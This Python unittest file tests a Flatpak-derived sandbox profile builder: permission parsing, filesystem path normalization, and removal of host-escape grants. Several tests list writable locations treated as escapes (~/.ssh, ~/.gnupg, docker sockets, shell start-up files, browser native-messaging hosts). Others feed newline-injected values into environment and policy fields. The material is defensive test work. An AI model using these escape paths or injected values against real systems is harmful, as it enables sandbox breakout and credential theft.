# SPDX-License-Identifier: GPL-3.0-or-later
#
# Derived from Flatpak (https://github.com/flatpak/flatpak), which is
# LGPL-2.1-or-later; distributed here under GPL-3.0-or-later as permitted
# by section 3 of the LGPL-2.1. Flatpak's copyright notices are retained.
#
# Unit tests for flatnix-mkprofile (stdlib unittest).
#   python3 -I -B lib/tests/test_mkprofile.py <path to lib/mkprofile> <fixture db dir> \
#     [<db/flathub-permissions.json> [<lib/data/aliases.json> \
#     [<launcher/profile.schema.json> [<lib/data/nix-overrides.json> \
#     [<tests/fixtures/size-format.json> [<tests/fixtures/bind-destinations.json>]]]]]]
# Permission tests are ports of Flatpak's own internal tests
# (common/flatpak-context.c, flatpak_permissions_test_*).
#   Copyright © 2014-2018 Red Hat, Inc
#   Copyright © 2024 GNOME Foundation, Inc.

import contextlib
import inspect
import io
import json
import os
import re
import shutil
import sys
import tempfile
import unittest
import xml.etree.ElementTree as ET
from unittest import mock

sys.path.insert(
    0,
    sys.argv.pop(1)
    if len(sys.argv) > 1
    else os.path.join(os.path.dirname(__file__), "..", "mkprofile"),
)
FIXDB = (
    sys.argv.pop(1)
    if len(sys.argv) > 1
    else os.path.join(os.path.dirname(__file__), "fixtures", "db")
)

FULLDB = (
    sys.argv.pop(1)
    if len(sys.argv) > 1
    else os.path.join(os.path.dirname(__file__), "..", "..", "db", "flathub-permissions.json")
)

ALIASES = (
    sys.argv.pop(1)
    if len(sys.argv) > 1
    else os.path.join(os.path.dirname(__file__), "..", "data", "aliases.json")
)

# the launcher's profile schema (launcher/profile.schema.json): what the
# launcher's reader accepts
SCHEMA = (
    sys.argv.pop(1)
    if len(sys.argv) > 1
    else os.path.join(os.path.dirname(__file__), "..", "..", "launcher", "profile.schema.json")
)

# the curated per-app finish-args for nixpkgs builds
NIX_OVERRIDES = (
    sys.argv.pop(1)
    if len(sys.argv) > 1
    else os.path.join(os.path.dirname(__file__), "..", "data", "nix-overrides.json")
)

# the size formatter's cases (tests/fixtures/size-format.json), shared with
# the launcher's size() (launcher/src/run/info.rs)
SIZE_CASES = (
    sys.argv.pop(1)
    if len(sys.argv) > 1
    else os.path.join(
        os.path.dirname(__file__), "..", "..", "tests", "fixtures", "size-format.json"
    )
)

# where an extraBinds entry may be mounted (tests/fixtures/bind-destinations.json),
# shared with the launcher's check_extra_bind (launcher/src/run/mod.rs)
BIND_DESTINATIONS = (
    sys.argv.pop(1)
    if len(sys.argv) > 1
    else os.path.join(
        os.path.dirname(__file__), "..", "..", "tests", "fixtures", "bind-destinations.json"
    )
)

from flatnix_mkprofile import appid as A  # noqa: E402
from flatnix_mkprofile import component as D  # noqa: E402
from flatnix_mkprofile import context as C  # noqa: E402
from flatnix_mkprofile import engine as G  # noqa: E402
from flatnix_mkprofile import exports as X  # noqa: E402
from flatnix_mkprofile import fhsmode as FM  # noqa: E402
from flatnix_mkprofile import keyfile as K  # noqa: E402
from flatnix_mkprofile import scripts  # noqa: E402
from flatnix_mkprofile import store as S  # noqa: E402
from flatnix_mkprofile import units as U  # noqa: E402
from flatnix_mkprofile import wrap as W  # noqa: E402
from flatnix_mkprofile import wrapcli as WC  # noqa: E402


def set_store(path):
    """Use `path` for /nix/store in every module of the builder that has it."""
    for name, mod in list(sys.modules.items()):
        if name.startswith("flatnix_mkprofile.") and hasattr(mod, "STORE"):
            mod.STORE = path


class SizeFormat(unittest.TestCase):
    def test_shared_cases(self):
        # the same cases as the launcher's size() (launcher/src/run/info.rs,
        # size_matches_the_shared_cases): the two must agree
        from flatnix_mkprofile.cli import _size

        with open(SIZE_CASES) as f:
            cases = json.load(f)["cases"]
        self.assertTrue(cases)
        for n, want in cases:
            with self.subTest(n=n):
                self.assertEqual(_size(n), want)


class PermissionsFlatpakVectors(unittest.TestCase):
    STRV = [
        "allowed",
        "cond1",
        "if:cond1:check1",
        "if:cond1:check2",
        "cond2",
        "if:cond2:check3",
        "!cond3",
        "cond3",
        "if:cond3:check3",
        "!disallowed",
    ]

    def test_basic_roundtrip(self):
        p = C.Permissions([])
        p.from_strv(self.STRV)
        self.assertEqual(len(p.table), 5)
        a = p.table["allowed"]
        self.assertTrue(a.allowed and a.reset and not a.conditionals)
        d = p.table["disallowed"]
        self.assertTrue(not d.allowed and d.reset and not d.conditionals)
        c1 = p.table["cond1"]
        self.assertEqual(
            (c1.allowed, c1.reset, c1.conditionals), (False, False, ["check1", "check2"])
        )
        c3 = p.table["cond3"]
        self.assertEqual((c3.allowed, c3.reset, c3.conditionals), (False, True, ["check3"]))
        self.assertEqual(p.to_strv(False), self.STRV)

    def test_merge(self):
        p = C.Permissions([])
        p.from_strv(self.STRV)
        for other, exp in (
            ("allowed", (True, True, 0)),
            ("disallowed", (False, True, 0)),
            ("cond2", (False, False, 3)),
            ("cond3", (False, True, 1)),
        ):
            c = p.table["cond1"].dup()
            c.merge(p.table[other])
            self.assertEqual((c.allowed, c.reset, len(c.conditionals)), exp, other)

    def test_backwards_compat(self):
        for seq, exp in (
            ([("foo",), (None,)], (True, True, [])),
            ([(None,), ("foo",), (None,)], (True, True, [])),
            ([("foo",), (None,), ("bar",)], (False, False, ["bar", "foo"])),
            # a repeated bare name swaps the conditionals back (as in Flatpak)
            ([("foo",), (None,), (None,)], (True, True, ["foo"])),
            ([("foo",), (None,), (None,), ("bar",)], (False, True, ["bar"])),
        ):
            perm = C.Permission()
            for (cond,) in seq:
                perm.deserialize(False, cond)
            self.assertEqual((perm.allowed, perm.reset, perm.conditionals), exp)

    def test_merge_allowed_with_inert_conditionals(self):
        # found by fuzzing (launcher/fuzz, target metadata): merging such a
        # permission used to fail an assertion
        p = C.Permissions(C.SOCKETS)
        p.from_strv(["if:x11:has-wayland", "x11", "x11"])
        q = C.Permissions(C.SOCKETS)
        q.from_strv(["if:x11:has-wayland"])
        q.merge(p)
        self.assertTrue(q.table["x11"].allowed)
        self.assertEqual(q.to_strv(True), ["x11"])

    def test_fallback_x11(self):
        base = C.Permissions(C.SOCKETS)
        base.from_strv(["fallback-x11", "wayland"])
        # conditional x11 does not reset fallback-x11
        o = C.Permissions(C.SOCKETS)
        o.from_strv(["if:x11:foo"])
        r = C.Permissions(C.SOCKETS)
        r.table = {k: v.dup() for k, v in base.table.items()}
        r.merge(o)
        self.assertEqual(sorted(r.table), ["fallback-x11", "wayland", "x11"])
        self.assertTrue(r.table["fallback-x11"].allowed)
        # x11 resets fallback-x11
        o = C.Permissions(C.SOCKETS)
        o.from_strv(["x11"])
        r = C.Permissions(C.SOCKETS)
        r.table = {k: v.dup() for k, v in base.table.items()}
        r.merge(o)
        self.assertEqual(sorted(r.table), ["wayland", "x11"])

    def test_profile_serialization_drops_backcompat_name(self):
        ctx = C.parse_finish_args(["--device-if=all:!has-input-device", "--socket=wayland"])
        self.assertEqual(ctx.devices.profile_list(), ["if:all:!has-input-device"])
        self.assertEqual(ctx.devices.to_strv(True), ["all", "if:all:!has-input-device"])


class FinishArgs(unittest.TestCase):
    def test_own_name_wildcards_are_whole_elements(self):
        # docs/troubleshooting.md, "An app fails when it asks for a bus
        # name": a tray item's name is granted exactly or as <prefix>.*;
        # xdg-dbus-proxy has no glob inside a name element
        for name in (
            "org.kde.StatusNotifierItem-2-1",
            "org.kde.StatusNotifierItem-org.example.*",
        ):
            ctx = C.parse_finish_args([f"--own-name={name}"])
            self.assertEqual(ctx.session_bus, {name: "own"})
        for name in ("org.kde.StatusNotifierItem-*", "org.kde.*Item", "org.*.Item"):
            with self.assertRaises(C.ContextError, msg=name):
                C.parse_finish_args([f"--own-name={name}"])

    def test_all_accepted_options(self):
        ctx = C.parse_finish_args(
            [
                "--share=network",
                "--unshare=ipc",
                "--share-if=network:has-wayland",
                "--socket=pulseaudio",
                "--nosocket=x11",
                "--socket-if=wayland:true",
                "--device=dri",
                "--nodevice=kvm",
                "--device-if=usb:has-usb-device",
                "--allow=devel",
                "--disallow=multiarch",
                "--allow-if=bluetooth:false",
                "--filesystem=xdg-download",
                "--nofilesystem=home",
                "--persist=.foo/",
                "--env=A=1=2",
                "--unset-env=B",
                "--own-name=org.x.Y",
                "--talk-name=org.x.*",
                "--no-talk-name=org.z.Z",
                "--system-own-name=org.s.O",
                "--system-talk-name=org.s.T",
                "--system-no-talk-name=org.s.N",
                "--a11y-own-name=org.a11y.Foo",
                "--add-policy=Tracker3.dbus=Music",
                "--remove-policy=Tracker3.dbus=Video",
                "--usb=vnd:0FD9",
                "--nousb=all",
                "--filesystem",
                "~/Games:ro",
            ]
        )
        perms = ctx.profile_permissions()
        self.assertEqual(perms["context"]["shared"], ["network"])
        self.assertEqual(perms["context"]["sockets"], ["pulseaudio", "if:wayland:true"])
        self.assertEqual(perms["context"]["filesystems"], ["xdg-download", "!home", "~/Games:ro"])
        self.assertEqual(perms["context"]["persistent"], [".foo"])
        self.assertEqual(perms["environment"], {"A": "1=2", "B": None})
        self.assertEqual(perms["sessionBus"], {"org.x.Y": "own", "org.x.*": "talk"})
        self.assertEqual(perms["systemBus"], {"org.s.O": "own", "org.s.T": "talk"})
        self.assertEqual(perms["a11yBus"], {"org.a11y.Foo": "own"})
        self.assertEqual(perms["policies"], {"Tracker3": {"dbus": ["Music"]}})
        self.assertEqual(
            perms["usb"], {"enumerable-devices": ["vnd:0fd9"], "hidden-devices": ["all"]}
        )

    def test_usb_list_and_no_desktop(self):
        ctx = C.parse_finish_args(
            [
                "--no-desktop",
                "--usb=vnd:0FD9",
                "--usb-list=# comment;vnd:dead\nvnd:0fd9;!all;;cls:0e:*\r\n!dev:1234+vnd:BEEF",
            ]
        )
        self.assertEqual(
            ctx.profile_usb(),
            {
                "enumerable-devices": ["vnd:0fd9", "cls:0e:*"],
                "hidden-devices": ["all", "dev:1234+vnd:beef"],
            },
        )
        for bad in (["--usb-list=vnd:0fd9;bogus"], ["--usb-list=!"], ["--no-desktop=1"]):
            with self.assertRaises(C.ContextError, msg=bad):
                C.parse_finish_args(bad)

    def test_rejections(self):
        for bad in (
            ["--env-fd=3"],
            ["--usb-list-file=/x"],
            ["--require-version=1.0"],
            ["--socket=bogus"],
            ["--filesystem=/"],
            ["--filesystem=/a/../b"],
            ["--filesystem=xdg-run"],
            ["--filesystem=xdg-run/.flatpak/123"],
            ["--filesystem=xdg-run/.dbus-proxy:ro"],
            ["--filesystem=/run/user/1000/.flatpak"],
            ["--filesystem=/run/user/1000/.flatpak-helper"],
            ["--filesystem=/run/user/1000"],
            ["--nofilesystem=xdg-run/flatpak-info"],
            ["--socket-if=fallback-x11:true"],
            ["--own-name=:1.2"],
            ["--own-name=noDots"],
            ["--add-policy=nodot=x"],
            ["--add-policy=a.b=!x"],
            ["--env==x"],
            ["--unset-env=A=B"],
            ["--usb=dev:1234"],
            ["--persist=/abs"],
            ["--filesystem=host-reset"],
            ["notanoption"],
            ["--filesystem"],
            # typos in the mode suffix would silently grant read-write
            ["--filesystem=xdg-download:rwx"],
            ["--filesystem=xdg-download:RO"],
            ["--filesystem=~/x:r"],
            # names /.flatpak-info cannot hold as written (the launcher
            # refuses a profile with them; found by fuzzing launcher/fuzz)
            ["--env=A\nB=1"],
            ["--env=#A=1"],
            ["--env=A[x]=1"],
            ["--unset-env="],
            ["--unset-env=A\n[Application]"],
            ["--add-policy=.k=v"],
            ["--add-policy=s.=v"],
            ["--add-policy=a=b.k=v"],
            ["--add-policy=s.k\n[x]=v"],
            ["--remove-policy=s].k=v"],
        ):
            with self.assertRaises(C.ContextError, msg=bad):
                C.parse_finish_args(bad)
        ctx = C.parse_finish_args(["--env=A B=1", "--add-policy=s.k=v"])
        self.assertEqual(ctx.env, {"A B": "1"})

    def test_db_suffixes_stay_lenient(self):
        # the Flathub layer keeps Flatpak's behaviour (warning, read-write)
        self.assertEqual(C.parse_filesystem("xdg-download:rwx", False), ("xdg-download", C.MODE_RW))
        self.assertEqual(C.parse_finish_args(["--filesystem=~/x\\:y:ro"]).filesystems, {"~/x:y": 1})

    def test_filesystem_normalization(self):
        cases = {
            "~": "home",
            "home/x": "~/x",
            "/a//b/./c/": "/a/b/c",
            "/a/.": "/a",
            "xdg-config/x//y": "xdg-config/x/y",
            "host-os": "host-os",
        }
        for i, o in cases.items():
            self.assertEqual(C.parse_filesystem(i, False)[0], o, i)
        self.assertEqual(C.parse_filesystem("host:reset", True), ("host-reset", C.MODE_NONE))
        self.assertEqual(C.unparse_filesystem_flags("/a:b", C.MODE_RO), "/a\\:b:ro")

    def test_hidden_path_ending_in_reset(self):
        # found by fuzzing (launcher/fuzz, target metadata): written as
        # "!/a:reset", which the launcher refuses to parse
        self.assertEqual(C.unparse_filesystem_flags("/a-reset", C.MODE_NONE), "!/a-reset")
        self.assertEqual(C.unparse_filesystem_flags("host-reset", C.MODE_NONE), "!host:reset")

    def test_host_reset_with_trailing_slashes(self):
        # found by fuzzing (launcher/fuzz, target filesystem): "host-reset/"
        # is the reset marker only once the slashes are cleaned up, and
        # then it must still be refused unless hidden (an assert used to
        # fail the build, and under python -O granted host read-write)
        for token in ("host-reset/", "host-reset///", "host-reset/.", "host-reset/:ro"):
            with self.assertRaises(C.ContextError, msg=token):
                C.parse_filesystem(token, False)
            with self.assertRaises(C.ContextError, msg=token):
                C.parse_finish_args([f"--filesystem={token}"])
        self.assertEqual(C.parse_filesystem("host-reset/", True), ("host-reset", C.MODE_NONE))
        ctx = C.parse_finish_args([])
        ctx.take_filesystem("host-reset", C.MODE_RW)
        self.assertEqual(ctx.filesystems, {})

    def test_host_reset_merge(self):
        base = C.parse_finish_args(["--filesystem=host", "--filesystem=~/x"])
        base.merge(C.parse_finish_args(["--nofilesystem=host:reset", "--filesystem=xdg-music"]))
        self.assertEqual(
            base.profile_context()["filesystems"], ["!host:reset", "!host", "xdg-music"]
        )

    def test_broad_filesystem_grants(self):
        ctx = C.parse_finish_args(
            [
                "--filesystem=host-os:ro",
                "--filesystem=~",
                "--filesystem=xdg-music",
                "--filesystem=host-etc",
            ]
        )
        self.assertEqual(C.broad_filesystem_grants(ctx), ["host-os:ro", "home"])
        ctx.merge(C.parse_finish_args(["--nofilesystem=home"]))
        self.assertEqual(C.broad_filesystem_grants(ctx), ["host-os:ro"])
        self.assertEqual(C.broad_filesystem_grants(ctx, {"home"}), [])
        ctx.merge(C.parse_finish_args(["--nofilesystem=host:reset"]))
        self.assertEqual(C.broad_filesystem_grants(ctx), [])
        # each key is revoked on its own (docs/security-tradeoffs.md 4.2):
        # --nofilesystem=host leaves home, only host:reset drops every grant
        ctx = C.parse_finish_args(
            ["--filesystem=host", "--filesystem=home", "--filesystem=xdg-run/gvfsd"]
        )
        ctx.merge(C.parse_finish_args(["--nofilesystem=host"]))
        self.assertEqual(C.broad_filesystem_grants(ctx), ["home"])
        ctx.merge(C.parse_finish_args(["--nofilesystem=home"]))
        self.assertEqual(C.broad_filesystem_grants(ctx), [])
        ctx.merge(C.parse_finish_args(["--nofilesystem=host:reset"]))
        self.assertNotIn("xdg-run/gvfsd", ctx.profile_context()["filesystems"])

    def test_strict(self):
        p = C.strict_context().profile_permissions()
        self.assertEqual(
            p["context"],
            {
                "shared": ["ipc"],
                "sockets": ["fallback-x11", "wayland"],
                "devices": ["dri"],
                "features": [],
                "filesystems": [],
                "persistent": [],
            },
        )


class DbLayer(unittest.TestCase):
    def setUp(self):
        with open(os.path.join(FIXDB, "flathub-permissions.json")) as f:
            self.db = json.load(f)

    def test_filters(self):
        dropped = []
        ctx = C.load_db_entry(self.db["org.example.Good"], dropped)
        p = ctx.profile_permissions()
        kinds = {(d["kind"], d["value"]) for d in dropped}
        self.assertIn(("shared", "bogus-share"), kinds)
        self.assertIn(("socket", "made-up-socket"), kinds)
        self.assertIn(("socket", "if:fallback-x11:true"), kinds)
        self.assertIn(("device", "if:kvm:no-such-condition"), kinds)
        self.assertIn(("filesystem", "xdg-run/.flatpak/1234"), kinds)
        self.assertIn(("filesystem", "/run/user/1000/.dbus-proxy"), kinds)
        self.assertIn(("filesystem", "/"), kinds)
        self.assertIn(("filesystem", "/foo/../bar"), kinds)
        self.assertIn(("filesystem", "nonsense"), kinds)
        self.assertIn(("persistent", "/abs"), kinds)
        self.assertIn(("persistent", ".."), kinds)
        self.assertIn(("bus-name", "1bad.name"), kinds)
        self.assertIn(("environment", "GIO_EXTRA_MODULES=/app/lib/gio/modules"), kinds)
        self.assertIn(
            ("environment", "XCURSOR_PATH=/run/host/user-share/icons:/run/host/share/icons"), kinds
        )
        self.assertEqual(
            p["context"]["filesystems"],
            ["host", "xdg-run/pipewire-0", "!~/.ssh", "~/Music:ro", "xdg-config/foo/bar:create"],
        )
        self.assertEqual(p["context"]["persistent"], [".mozilla"])
        self.assertEqual(p["context"]["devices"], ["if:all:!has-input-device", "dri"])
        self.assertEqual(
            p["context"]["sockets"], ["fallback-x11", "if:pulseaudio:has-wayland", "wayland", "x11"]
        )
        # unset-environment wins over [Environment]; flags and valid paths kept
        self.assertEqual(
            p["environment"],
            {"ELECTRON_TRASH": "gio", "EMPTY": "", "DATA": "/var/data/x", "GTK_MODULES": None},
        )
        self.assertEqual(p["sessionBus"], {"org.gtk.vfs.*": "talk", "org.example.Good.*": "own"})
        self.assertEqual(p["policies"], {"Tracker3": {"dbus": ["Music"]}})
        self.assertEqual(p["usb"]["enumerable-devices"], ["vnd:0fd9", "cls:0e:*"])

    def test_escape_grants(self):
        dropped = []
        entry = {
            "context": {
                "sockets": ["wayland", "session-bus"],
                "filesystems": [
                    "home",
                    "xdg-run/podman:ro",
                    "/run/docker.sock",
                    "~/.config/autostart:create",
                    "xdg-config/autostart:ro",
                    "xdg-data/applications",
                    "xdg-run/gvfs",
                ],
            },
            "sessionBus": {
                "org.freedesktop.Flatpak": "talk",
                "org.freedesktop.*": "talk",
                "org.freedesktop.systemd1": "talk",
                "org.freedesktop.Notifications": "talk",
            },
            "systemBus": {
                "org.freedesktop.systemd1": "talk",
                "org.freedesktop.Flatpak.SystemHelper": "talk",
            },
        }
        ctx = C.strip_escape_grants(C.load_db_entry(entry, dropped), dropped)
        prof = ctx.profile_permissions()
        self.assertEqual(prof["context"]["sockets"], ["wayland"])
        self.assertEqual(
            prof["context"]["filesystems"], ["home", "xdg-config/autostart:ro", "xdg-run/gvfs"]
        )
        self.assertEqual(prof["sessionBus"], {"org.freedesktop.Notifications": "talk"})
        # the system manager needs polkit: kept; the Flatpak system helper is
        # not a host-command interface either
        self.assertEqual(
            prof["systemBus"],
            {"org.freedesktop.systemd1": "talk", "org.freedesktop.Flatpak.SystemHelper": "talk"},
        )
        self.assertEqual(
            sorted(d["value"] for d in dropped),
            sorted(
                [
                    "/run/docker.sock",
                    "org.freedesktop.*=talk",
                    "org.freedesktop.Flatpak=talk",
                    "org.freedesktop.systemd1=talk",
                    "session-bus",
                    "~/.config/autostart:create",
                    "xdg-data/applications",
                    "xdg-run/podman:ro",
                ]
            ),
        )
        self.assertTrue(all(d["reason"].startswith("host-escape grant") for d in dropped))

    def test_host_socket_dirs_kept_read_only(self):
        # the runtime directories that hold sockets the launcher gives other
        # apps (keyring and gpg agents, the sound server): a writable
        # Flathub grant is kept read-only (connect() works through it), so
        # the app cannot replace a socket there
        for fs in (
            "xdg-run/keyring",
            "xdg-run/gnupg",
            "xdg-run/pulse",
            "xdg-run/pulse/native",
            "/run/user/1000/keyring",
        ):
            for mode in (C.MODE_RW, C.MODE_CREATE):
                dropped = []
                entry = {"context": {"filesystems": [C.unparse_filesystem_flags(fs, mode)]}}
                ctx = C.strip_escape_grants(C.load_db_entry(entry, dropped), dropped)
                self.assertEqual(ctx.filesystems.get(fs), C.MODE_RO, (fs, mode))
                self.assertEqual(len(dropped), 1, dropped)
                self.assertTrue(dropped[0]["reason"].startswith(f"kept read-only as {fs}:ro"))
                self.assertFalse(dropped[0]["reason"].startswith("host-escape grant"))
        for fs in (
            "xdg-run/keyring:ro",
            "xdg-run/gnupg:ro",
            "xdg-run/keyringx",
            "xdg-run/pipewire-0",
        ):
            dropped = []
            entry = {"context": {"filesystems": [fs]}}
            C.strip_escape_grants(C.load_db_entry(entry, dropped), dropped)
            self.assertEqual(dropped, [], fs)

    def test_escape_grants_parent_directories(self):
        # a writable parent of an autostart/systemd/shell start-up location
        # is that location too (whole xdg-config, xdg-data, ~/.local are
        # broad grants instead: test_flathub_escape_grants_cover_desktop_shells);
        # read-only and unrelated grants stay
        for fs in (
            "~/.local/bin",
            "~/.local/bin/x",
            "xdg-config/fish",
            "~/.config/fish/conf.d",
            "~/.config/plasma-workspace/env",
            "xdg-data/dbus-1/services",
            "~/.zlogin",
            "~/.bash_login",
            "~/.xprofile",
            "~/.kshrc",
            # host programs that load or run what is written there without
            # the user running anything from it
            "xdg-config/gtk-3.0",
            "~/.config/gtk-3.0/settings.ini",
            "xdg-config/dconf",
            "~/.local/share/gnome-shell/extensions",
            "~/.local/share/nautilus-python/extensions",
            "xdg-config/sway",
            "~/.config/niri",
            "~/.mozilla",
            "~/.mozilla/native-messaging-hosts",
            "~/.config/chromium",
            "xdg-config/google-chrome-beta/NativeMessagingHosts",
            "~/.config/BraveSoftware/Brave-Browser/NativeMessagingHosts",
            "~/.var/app/org.chromium.Chromium/config/chromium/NativeMessagingHosts",
            "~/.ssh",
            "~/.gnupg",
            "~/.config/gnupg",
            "~/.gitconfig",
            "xdg-config/git",
            "~/.local/share/bash-completion/completions",
            "xdg-data/flatpak/overrides",
            "~/.local/share/flatpak",
            "~/.local/share/Steam",
            "xdg-data/Steam",
            "~/.steam",
            "~/.steam/steam",
            "xdg-config/openxr",
            "xdg-config/MangoHud",
            "xdg-config/pipewire",
            "~/bin",
            # client configurations that name the sound and print sockets
            "xdg-config/pulse",
            "~/.config/pulse/client.conf",
            "~/.pulse",
            "~/.cups",
            "~/.cups/client.conf",
            # retargets xdg-download, xdg-documents, ... of every app
            "xdg-config/user-dirs.dirs",
            "~/.config/user-dirs.dirs",
            # Nix: the configuration every host nix command reads (also the
            # launcher's own), nixpkgs' overlays, the profiles on PATH
            "xdg-config/nix",
            "~/.config/nix/nix.conf",
            "xdg-config/nixpkgs",
            "~/.config/nixpkgs/overlays",
            "xdg-config/home-manager",
            "~/.nix-profile",
            "~/.nix-defexpr",
            "~/.nix-channels",
            "~/.nixpkgs",
            "~/.local/state/nix",
            "~/.local/state/nix/profiles",
            # a directory between ~ and the profiles
            "~/.local/state",
        ):
            for mode in (C.MODE_RW, C.MODE_CREATE):
                self.assertIsNotNone(C.escape_filesystem_reason(fs, mode), (fs, mode))
            self.assertIsNone(C.escape_filesystem_reason(fs, C.MODE_RO), fs)
        for fs in (
            "xdg-config/gtk-4.0",
            "xdg-config/gitkraken",
            "~/.config/foo",
            "~/.local/share/Steam/steamapps",
            "~/.steam/steam/userdata",
            "~/.sshx",
            "~/binx",
            "xdg-data/NativeMessagingHostsX",
            "xdg-data/foo",
            "~/.local/state/foo",
            "xdg-config/nixx",
            "~/.localx",
        ):
            self.assertIsNone(C.escape_filesystem_reason(fs, C.MODE_RW), fs)
        for fs in ("xdg-config", "~/.config", "xdg-data", "~/.local", "~/.local/share"):
            self.assertIsNone(C.escape_filesystem_reason(fs, C.MODE_RW), fs)
            self.assertIn(fs, C.BROAD_FILESYSTEMS)
        dropped = []
        entry = {
            "context": {
                "filesystems": [
                    "xdg-config/gtk-3.0",
                    "~/.local/share/zsh",
                    "xdg-config/gtk-3.0/x:ro",
                ]
            }
        }
        ctx = C.strip_escape_grants(C.load_db_entry(entry, dropped), dropped)
        self.assertEqual(
            ctx.profile_permissions()["context"]["filesystems"], ["xdg-config/gtk-3.0/x:ro"]
        )
        self.assertEqual(
            sorted(d["value"] for d in dropped), ["xdg-config/gtk-3.0", "~/.local/share/zsh"]
        )

    def test_escape_grants_other_apps_data(self):
        # another app's data directory under ~/.var/app holds the code and
        # configuration that app runs with its own grants (flatnix's Steam
        # runs its client from ~/.var/app/com.valvesoftware.Steam); a
        # writable grant of all of them, of one whole, or of a location in
        # one that the app's home layout makes a host-escape location is an
        # escape. The path inside is read as that app's home: config/ is its
        # xdg-config, data/ its xdg-data.
        for fs in (
            "~/.var",
            "~/.var/app",
            "~/.var/app/com.valvesoftware.Steam",
            "~/.var/app/com.valvesoftware.Steam/data",
            "~/.var/app/com.valvesoftware.Steam/data/Steam",
            "~/.var/app/com.valvesoftware.Steam/.local",
            "~/.var/app/com.valvesoftware.Steam/.local/share",
            "~/.var/app/com.valvesoftware.Steam/.local/share/Steam",
            "~/.var/app/com.valvesoftware.Steam/.steam",
            "~/.var/app/com.valvesoftware.Steam/.steam/steam",
            "~/.var/app/com.discordapp.Discord",
            "~/.var/app/org.mozilla.firefox/.mozilla",
            "~/.var/app/org.mozilla.firefox/.mozilla/firefox",
            "~/.var/app/org.mozilla.firefox/config/mozilla/firefox",
            "~/.var/app/org.mozilla.Thunderbird/.thunderbird",
            "~/.var/app/org.example.App/config",
            "~/.var/app/org.example.App/config/autostart",
            "~/.var/app/org.example.App/.bashrc",
            # Steam's client inside its tree: one of its directories is as
            # good as the whole client
            "xdg-data/Steam/ubuntu12_32",
            "xdg-data/Steam/ubuntu12_64/steam-runtime",
            "~/.local/share/Steam/steam.sh",
            "~/.steam/steam/package",
            "~/.steam/root/linux64",
            "~/.var/app/com.valvesoftware.Steam/.local/share/Steam/ubuntu12_32",
            "~/.var/app/com.valvesoftware.Steam/data/Steam/bin",
            # the cli sandboxes' private homes ~/.var/cli/<name>: the tool
            # runs with its own grants from there; the path inside is read
            # as that home
            "~/.var/cli",
            "~/.var/cli/agent",
            "~/.var/cli/agent/.bashrc",
            "~/.var/cli/agent/.config",
            "~/.var/cli/agent/.config/git",
            "~/.var/cli/agent/.local/bin",
            "~/./.var/cli/agent/",
        ):
            for mode in (C.MODE_RW, C.MODE_CREATE):
                self.assertIsNotNone(C.escape_filesystem_reason(fs, mode), (fs, mode))
            self.assertIsNone(C.escape_filesystem_reason(fs, C.MODE_RO), fs)
        # the libraries and data the tools manage stay; a sibling of
        # ~/.var is not it
        for fs in (
            "~/.var/app/com.valvesoftware.Steam/data/Steam/steamapps",
            "~/.var/app/com.valvesoftware.Steam/.local/share/Steam/steamapps/compatdata",
            "~/.var/app/com.valvesoftware.Steam/.local/share/OuterWildsModManager",
            "~/.var/app/com.valvesoftware.Steam/data/Steam/userdata",
            "~/.var/app/com.heroicgameslauncher.hgl/config/heroic",
            "~/.var/app/org.example.App/cache",
            "~/.var/app/org.example.App/data/foo",
            "xdg-data/Steam/steamapps",
            "xdg-data/Steam/userdata",
            "xdg-data/Steam/compatibilitytools.dx",
            "~/.steam/steam/steamapps/common",
            "xdg-data/Steam/ubuntu12_32x",
            "~/.var/cli/agent/projects",
            "~/.var/cli/agent/.cache",
            "~/.var/clix",
            "~/.varx",
            "~/.var2/app",
        ):
            self.assertIsNone(C.escape_filesystem_reason(fs, C.MODE_RW), fs)
        # dropped from the Flathub layer as a host-escape grant
        dropped = []
        entry = {
            "context": {
                "filesystems": [
                    "~/.var/app/com.valvesoftware.Steam",
                    "~/.var/app",
                    "~/.var/app/com.valvesoftware.Steam/data/Steam/steamapps",
                    "~/.var/app/net.lutris.Lutris:ro",
                ]
            }
        }
        ctx = C.flathub_base_context(entry, dropped)
        self.assertEqual(
            sorted(ctx.profile_permissions()["context"]["filesystems"]),
            [
                "~/.var/app/com.valvesoftware.Steam/data/Steam/steamapps",
                "~/.var/app/net.lutris.Lutris:ro",
            ],
        )
        self.assertEqual(
            sorted(d["value"] for d in dropped),
            ["~/.var/app", "~/.var/app/com.valvesoftware.Steam"],
        )
        for d in dropped:
            self.assertTrue(d["reason"].startswith("host-escape grant"), d)
            self.assertIn("another app's data", d["reason"], d)

    def test_escape_grants_absolute_home_spelling(self):
        # a location of the list spelled as an absolute path in a home
        # directory is the same location, for a Flathub entry and for the
        # cli sandboxes' binds and permissions (wrapcli.report_checks)
        for fs in (
            "/home/alice/.bashrc",
            "/home/alice//.config/./autostart",
            "/root/.ssh",
            "/var/home/alice/.local/bin",
            "/home/alice/.local/share/Steam",
            "/home/alice/.var/app/org.mozilla.firefox/.mozilla",
        ):
            for mode in (C.MODE_RW, C.MODE_CREATE):
                self.assertIsNotNone(C.escape_filesystem_reason(fs, mode), (fs, mode))
            self.assertIsNone(C.escape_filesystem_reason(fs, C.MODE_RO), fs)
        for fs in ("/home/alice/Documents", "/home/alice", "/home", "/srv/.bashrc"):
            self.assertIsNone(C.escape_filesystem_reason(fs, C.MODE_RW), fs)
        dropped = []
        entry = {"context": {"filesystems": ["/home/alice/.bashrc", "/home/alice/Music"]}}
        ctx = C.flathub_base_context(entry, dropped)
        self.assertEqual(ctx.profile_permissions()["context"]["filesystems"], ["/home/alice/Music"])
        self.assertEqual([d["value"] for d in dropped], ["/home/alice/.bashrc"])

    def test_escape_grants_absolute_never_weaker(self):
        # an absolute path in a home directory is refused whenever its `~/`
        # spelling is, in every mode, and also when the home directory has
        # the name of an engine's socket directory: /home/podman or
        # /home/libvirt can be either
        engines = ("docker", "docker.sock", "podman", "libvirt", "containerd", "incus", "lxd")
        rels = [p.replace("*", "x") for p in C.PERSIST_LOCATIONS["home"]]
        rels += [".config/" + p.replace("*", "x") for p in C.PERSIST_LOCATIONS["xdg-config"]]
        rels += [".local/share/" + p.replace("*", "x") for p in C.PERSIST_LOCATIONS["xdg-data"]]
        rels += [".local/share/Steam", ".steam/steam/package", "x/NativeMessagingHosts"]
        rels += [".var", ".var/app/org.example.App", ".var/app/org.example.App/config/autostart"]
        rels += [".var/app/org.example.App/data/x", ".kube", "Documents", "images", "podman.sock"]
        rels += [e + tail for e in engines for tail in ("", "/x")]
        homes = ["/root"] + [f"{b}/{u}" for b in ("/home", "/var/home") for u in ("me", *engines)]
        for mode in (C.MODE_RO, C.MODE_RW, C.MODE_CREATE):
            for rel in rels:
